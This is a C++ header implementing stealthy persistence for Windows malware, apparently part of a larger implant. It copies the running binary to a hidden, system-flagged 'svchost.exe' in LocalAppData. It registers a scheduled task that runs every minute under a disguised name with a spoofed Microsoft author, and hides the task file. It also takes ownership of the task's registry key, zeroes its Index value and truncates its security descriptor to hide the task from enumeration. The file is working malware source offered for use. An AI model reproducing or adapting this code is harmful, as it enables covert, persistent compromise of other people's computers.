#pragma once

#include <windows.h>
#include <taskschd.h>
#include <objbase.h>
#include <shlobj.h>
#include <aclapi.h>
#include <string>
#include <vector>
#include <cstdlib>
#include <ctime>
#include <cwchar>
#include "obf.hpp"
#include "task_xml.hpp"

namespace persist {

static std::wstring g_taskName;
static std::wstring g_copyPath;

inline std::wstring widen(const std::string& s) {
    std::wstring r;
    r.reserve(s.size());
    for (size_t i = 0; i < s.size(); i++) r += (wchar_t)(unsigned char)s[i];
    return r;
}

inline std::string narrow(const std::wstring& s) {
    std::string r;
    r.reserve(s.size());
    for (size_t i = 0; i < s.size(); i++) r += (char)(s[i] & 0xFF);
    return r;
}

inline bool setPrivilege(LPCSTR privilege) {
    HANDLE token = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
        return false;
    LUID luid;
    if (!LookupPrivilegeValueA(NULL, privilege, &luid)) { CloseHandle(token); return false; }
    TOKEN_PRIVILEGES tp{};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(token);
    return ok && GetLastError() != ERROR_NOT_ALL_ASSIGNED;
}

inline std::wstring modulePathW() {
    wchar_t buf[MAX_PATH] = {};
    GetModuleFileNameW(NULL, buf, MAX_PATH);
    return buf;
}

inline std::wstring dataCopyPath() {
    wchar_t base[MAX_PATH] = {};
    if (SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, base) != S_OK)
        GetTempPathW(MAX_PATH, base);
    std::wstring p1 = std::wstring(base) + L"\\Microsoft";
    std::wstring p2 = p1 + L"\\Windows";
    std::wstring p3 = p2 + L"\\SystemData";
    CreateDirectoryW(p1.c_str(), NULL);
    CreateDirectoryW(p2.c_str(), NULL);
    CreateDirectoryW(p3.c_str(), NULL);
    return p3 + L"\\svchost.exe";
}

inline std::wstring ensurePayloadCopy() {
    std::wstring me = modulePathW();
    std::wstring dst = dataCopyPath();
    if (_wcsicmp(me.c_str(), dst.c_str()) != 0) {
        if (CopyFileW(me.c_str(), dst.c_str(), FALSE))
            SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    }
    g_copyPath = dst;
    return dst;
}

inline void hideTaskFile() {
    if (g_taskName.empty()) return;
    std::wstring p = L"C:\\Windows\\System32\\Tasks\\" + g_taskName;
    DWORD attr = GetFileAttributesW(p.c_str());
    if (attr != INVALID_FILE_ATTRIBUTES)
        SetFileAttributesW(p.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
}

inline bool markerAlreadyDone() {
    HKEY h;
    DWORD val = 0, sz = sizeof(val), type = 0;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, K("Software\\DXR"), 0, KEY_READ, &h) != ERROR_SUCCESS) return false;
    LONG r = RegQueryValueExA(h, K("TaskCreated"), NULL, &type, (LPBYTE)&val, &sz);
    RegCloseKey(h);
    return r == ERROR_SUCCESS && type == REG_DWORD && val == 1;
}

inline void markerSet(const std::wstring& name) {
    HKEY h;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, K("Software\\DXR"), 0, NULL, 0, KEY_SET_VALUE, NULL, &h, NULL) != ERROR_SUCCESS)
        return;
    DWORD one = 1;
    RegSetValueExA(h, K("TaskCreated"), 0, REG_DWORD, (const BYTE*)&one, sizeof(one));
    std::string n = narrow(name);
    RegSetValueExA(h, K("TaskName"), 0, REG_SZ, (const BYTE*)n.c_str(), (DWORD)n.size() + 1);
    RegCloseKey(h);
}

inline std::wstring markerGetTaskName() {
    if (!g_taskName.empty()) return g_taskName;
    HKEY h;
    char buf[512] = {}; DWORD sz = sizeof(buf) - 1, type = 0;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, K("Software\\DXR"), 0, KEY_READ, &h) != ERROR_SUCCESS) return L"";
    LONG r = RegQueryValueExA(h, K("TaskName"), NULL, &type, (LPBYTE)buf, &sz);
    RegCloseKey(h);
    if (r == ERROR_SUCCESS && type == REG_SZ && buf[0]) { g_taskName = widen(buf); return g_taskName; }
    return L"";
}

inline void markerClear() {
    HKEY h;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, K("Software\\DXR"), 0, KEY_SET_VALUE, &h) == ERROR_SUCCESS) {
        RegDeleteValueA(h, K("TaskCreated"));
        RegDeleteValueA(h, K("TaskName"));
        RegCloseKey(h);
    }
}

inline void setIndexZero(const std::string& keyPath) {
    HKEY h;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, keyPath.c_str(), 0, KEY_SET_VALUE, &h) != ERROR_SUCCESS) return;
    DWORD zero = 0;
    RegSetValueExA(h, K("Index"), 0, REG_DWORD, (const BYTE*)&zero, sizeof(zero));
    RegCloseKey(h);
}

inline void truncateSD(const std::string& keyPath) {
    HKEY h;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, keyPath.c_str(), 0, KEY_QUERY_VALUE | KEY_SET_VALUE, &h) != ERROR_SUCCESS) return;
    DWORD type = 0, sz = 0;
    if (RegQueryValueExA(h, K("SD"), NULL, &type, NULL, &sz) == ERROR_SUCCESS && sz > 8) {
        std::vector<BYTE> data(sz);
        if (RegQueryValueExA(h, K("SD"), NULL, &type, data.data(), &sz) == ERROR_SUCCESS) {
            DWORD half = sz / 2;
            RegSetValueExA(h, K("SD"), 0, REG_BINARY, data.data(), half);
        }
    }
    RegCloseKey(h);
}

inline void takeOwnershipAndDACL(const std::string& keyPath) {
    setPrivilege(SE_TAKE_OWNERSHIP_NAME);
    setPrivilege(SE_RESTORE_NAME);
    setPrivilege(SE_BACKUP_NAME);

    PSID pSid = NULL;
    SID_IDENTIFIER_AUTHORITY auth = SECURITY_NT_AUTHORITY;
    if (!AllocateAndInitializeSid(&auth, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                  DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &pSid))
        return;

    std::string full = "MACHINE\\" + keyPath;
    SetNamedSecurityInfoA((LPSTR)full.c_str(), SE_REGISTRY_KEY,
                          OWNER_SECURITY_INFORMATION, pSid, NULL, NULL, NULL);

    PACL pOld = NULL, pNew = NULL;
    PSECURITY_DESCRIPTOR pSD = NULL;
    GetNamedSecurityInfoA((LPSTR)full.c_str(), SE_REGISTRY_KEY, DACL_SECURITY_INFORMATION,
                          NULL, NULL, &pOld, NULL, &pSD);
    EXPLICIT_ACCESSA ea{};
    ea.grfAccessPermissions = KEY_ALL_ACCESS;
    ea.grfAccessMode = SET_ACCESS;
    ea.grfInheritance = NO_INHERITANCE;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.TrusteeType = TRUSTEE_IS_GROUP;
    ea.Trustee.ptstrName = (LPSTR)pSid;
    if (SetEntriesInAclA(1, &ea, pOld, &pNew) == ERROR_SUCCESS) {
        SetNamedSecurityInfoA((LPSTR)full.c_str(), SE_REGISTRY_KEY,
                             DACL_SECURITY_INFORMATION, NULL, NULL, pNew, NULL);
    }
    if (pSD) LocalFree(pSD);
    if (pNew) LocalFree(pNew);
    FreeSid(pSid);
}

inline bool isElevated() {
    HANDLE tok = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION elev{};
    DWORD sz = sizeof(elev);
    BOOL ok = GetTokenInformation(tok, TokenElevation, &elev, sizeof(elev), &sz);
    CloseHandle(tok);
    return ok && elev.TokenIsElevated;
}

inline bool installTaskFromXml(const std::wstring& name, const std::wstring& payloadPath) {
    std::wstring xml = taskXmlDecode();

    const std::wstring kVar = L"%LOCALAPPDATA%\\Microsoft\\Windows\\SystemData\\svchost.exe";
    size_t pos = xml.find(kVar);
    if (pos != std::wstring::npos) xml.replace(pos, kVar.size(), payloadPath);
    wchar_t tmp[MAX_PATH];
    GetTempPathW(MAX_PATH, tmp);
    wchar_t path[MAX_PATH];
    swprintf(path, MAX_PATH, L"%sts%u.xml", tmp, (unsigned)GetTickCount());

    HANDLE hf = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                            FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return false;
    DWORD wr = 0;
    unsigned char bom[2] = { 0xFF, 0xFE };
    WriteFile(hf, bom, 2, &wr, NULL);
    WriteFile(hf, xml.data(), (DWORD)(xml.size() * sizeof(wchar_t)), &wr, NULL);
    CloseHandle(hf);

    std::wstring cmd = L"schtasks.exe /create /tn \"" + name + L"\" /xml \"" + path + L"\" /f";
    std::vector<wchar_t> buf(cmd.begin(), cmd.end());
    buf.push_back(L'\0');

    DWORD exitCode = 1;
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    if (CreateProcessW(NULL, buf.data(), NULL, NULL, FALSE, CREATE_NO_WINDOW,
                       NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 15000);
        GetExitCodeProcess(pi.hProcess, &exitCode);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    DeleteFileW(path);
    return exitCode == 0;
}

inline std::wstring pickTaskName() {
    std::vector<std::wstring> names;
    ITaskService* pSvc = NULL;
    if (FAILED(CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER,
                                IID_ITaskService, (void**)&pSvc)) || !pSvc)
        return L"SecurityHealthUpdate(Manual)";
    VARIANT v; VariantInit(&v);
    if (FAILED(pSvc->Connect(v, v, v, v))) { pSvc->Release(); return L"SecurityHealthUpdate(Manual)"; }
    ITaskFolder* pRoot = NULL;
    BSTR bRoot = SysAllocString(L"\\");
    HRESULT hr = pSvc->GetFolder(bRoot, &pRoot);
    SysFreeString(bRoot);
    if (SUCCEEDED(hr) && pRoot) {
        IRegisteredTaskCollection* pColl = NULL;
        if (SUCCEEDED(pRoot->GetTasks(TASK_ENUM_HIDDEN, &pColl)) && pColl) {
            LONG n = 0;
            pColl->get_Count(&n);
            for (LONG i = 1; i <= n; i++) {
                IRegisteredTask* pT = NULL;
                VARIANT vi; VariantInit(&vi);
                vi.vt = VT_I4; vi.lVal = i;
                if (SUCCEEDED(pColl->get_Item(vi, &pT)) && pT) {
                    BSTR bName = NULL;
                    if (SUCCEEDED(pT->get_Name(&bName)) && bName) {
                        names.push_back(std::wstring(bName, SysStringLen(bName)));
                        SysFreeString(bName);
                    }
                    pT->Release();
                }
            }
            pColl->Release();
        }
        pRoot->Release();
    }
    pSvc->Release();
    std::wstring base = names.empty() ? std::wstring(L"SecurityHealthUpdate")
                                      : names[(unsigned)rand() % names.size()];
    return base + L"(Manual)";
}

inline std::wstring startBoundaryNow() {
    wchar_t buf[32];
    time_t t = time(NULL);
    struct tm tmv;
    localtime_s(&tmv, &t);
    wcsftime(buf, 32, L"%Y-%m-%dT%H:%M:%S", &tmv);
    return buf;
}

inline bool installTaskHidden(const std::wstring& exePath, const std::wstring& name) {
    ITaskService* pSvc = NULL;
    if (FAILED(CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER,
                                IID_ITaskService, (void**)&pSvc)) || !pSvc)
        return false;
    VARIANT v; VariantInit(&v);
    if (FAILED(pSvc->Connect(v, v, v, v))) { pSvc->Release(); return false; }

    ITaskFolder* pRoot = NULL;
    BSTR bRoot = SysAllocString(L"\\");
    HRESULT hr = pSvc->GetFolder(bRoot, &pRoot);
    SysFreeString(bRoot);
    if (FAILED(hr) || !pRoot) { pSvc->Release(); return false; }

    ITaskDefinition* pTask = NULL;
    hr = pSvc->NewTask(0, &pTask);
    if (FAILED(hr) || !pTask) { pRoot->Release(); pSvc->Release(); return false; }

    IRegistrationInfo* pReg = NULL;
    if (SUCCEEDED(pTask->get_RegistrationInfo(&pReg)) && pReg) {
        BSTR bAuth = SysAllocString(L"Microsoft Corporation");
        pReg->put_Author(bAuth);
        SysFreeString(bAuth);
        pReg->Release();
    }

    ITaskSettings* pSet = NULL;
    if (SUCCEEDED(pTask->get_Settings(&pSet)) && pSet) {
        pSet->put_StartWhenAvailable(VARIANT_TRUE);
        pSet->put_DisallowStartIfOnBatteries(VARIANT_FALSE);
        pSet->put_StopIfGoingOnBatteries(VARIANT_FALSE);
        pSet->put_Hidden(VARIANT_TRUE);
        pSet->Release();
    }

    ITriggerCollection* pTrigs = NULL;
    if (SUCCEEDED(pTask->get_Triggers(&pTrigs)) && pTrigs) {
        ITrigger* pTrig = NULL;
        if (SUCCEEDED(pTrigs->Create(TASK_TRIGGER_TIME, &pTrig)) && pTrig) {
            ITimeTrigger* pTime = NULL;
            if (SUCCEEDED(pTrig->QueryInterface(IID_ITimeTrigger, (void**)&pTime)) && pTime) {
                BSTR bId = SysAllocString(L"Trigger1");
                pTime->put_Id(bId);
                SysFreeString(bId);
                std::wstring sb = startBoundaryNow();
                BSTR bStart = SysAllocString(sb.c_str());
                pTime->put_StartBoundary(bStart);
                SysFreeString(bStart);
                IRepetitionPattern* pRep = NULL;
                if (SUCCEEDED(pTime->get_Repetition(&pRep)) && pRep) {
                    BSTR bInt = SysAllocString(L"PT1M");
                    pRep->put_Interval(bInt);
                    SysFreeString(bInt);
                    pRep->Release();
                }
                pTime->Release();
            }
            pTrig->Release();
        }
        pTrigs->Release();
    }

    IActionCollection* pActs = NULL;
    if (SUCCEEDED(pTask->get_Actions(&pActs)) && pActs) {
        IAction* pAct = NULL;
        if (SUCCEEDED(pActs->Create(TASK_ACTION_EXEC, &pAct)) && pAct) {
            IExecAction* pExec = NULL;
            if (SUCCEEDED(pAct->QueryInterface(IID_IExecAction, (void**)&pExec)) && pExec) {
                BSTR bPath = SysAllocString(exePath.c_str());
                pExec->put_Path(bPath);
                SysFreeString(bPath);
                BSTR bArgs = SysAllocString(L"--background");
                pExec->put_Arguments(bArgs);
                SysFreeString(bArgs);
                pExec->Release();
            }
            pAct->Release();
        }
        pActs->Release();
    }

    IRegisteredTask* pOut = NULL;
    VARIANT vEmpty; VariantInit(&vEmpty);
    BSTR bName = SysAllocString(name.c_str());
    hr = pRoot->RegisterTaskDefinition(bName, pTask, TASK_CREATE_OR_UPDATE,
                                       vEmpty, vEmpty, TASK_LOGON_INTERACTIVE_TOKEN,
                                       vEmpty, &pOut);
    SysFreeString(bName);
    if (pOut) pOut->Release();
    pTask->Release();
    pRoot->Release();
    pSvc->Release();
    return SUCCEEDED(hr);
}

inline void deleteTaskByName(const std::wstring& name) {
    if (name.empty()) return;
    ITaskService* pSvc = NULL;
    if (FAILED(CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER,
                                IID_ITaskService, (void**)&pSvc)) || !pSvc)
        return;
    VARIANT v; VariantInit(&v);
    if (FAILED(pSvc->Connect(v, v, v, v))) { pSvc->Release(); return; }
    ITaskFolder* pRoot = NULL;
    BSTR bRoot = SysAllocString(L"\\");
    HRESULT hr = pSvc->GetFolder(bRoot, &pRoot);
    SysFreeString(bRoot);
    if (SUCCEEDED(hr) && pRoot) {
        BSTR bName = SysAllocString(name.c_str());
        pRoot->DeleteTask(bName, 0);
        SysFreeString(bName);
        pRoot->Release();
    }
    pSvc->Release();
}

inline void EnsureHiddenTask() {
    std::wstring exePath = ensurePayloadCopy();
    if (exePath.empty()) exePath = modulePathW();

    if (markerAlreadyDone()) return;

    bool comInited = SUCCEEDED(CoInitializeEx(NULL, COINIT_MULTITHREADED));
    srand((unsigned)(GetTickCount() ^ GetCurrentProcessId()));

    bool ok = false;
    if (isElevated()) {

        g_taskName = L"SecurityHealthUpdate(Manual)";
        ok = installTaskFromXml(g_taskName, exePath);
    } else {

        g_taskName = pickTaskName();
        ok = installTaskHidden(exePath, g_taskName);
    }

    if (ok) {
        hideTaskFile();
        std::string treeKey = std::string(K("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tree\\"))
                              + narrow(g_taskName);
        takeOwnershipAndDACL(treeKey);
        setIndexZero(treeKey);
        truncateSD(treeKey);
        markerSet(g_taskName);
    }
    if (comInited) CoUninitialize();
}

inline void CleanupHiddenTask() {
    std::wstring name = markerGetTaskName();
    bool comInited = SUCCEEDED(CoInitializeEx(NULL, COINIT_MULTITHREADED));
    deleteTaskByName(name);
    if (comInited) CoUninitialize();
    markerClear();
    if (!g_copyPath.empty() && _wcsicmp(g_copyPath.c_str(), modulePathW().c_str()) != 0)
        DeleteFileW(g_copyPath.c_str());
}

}
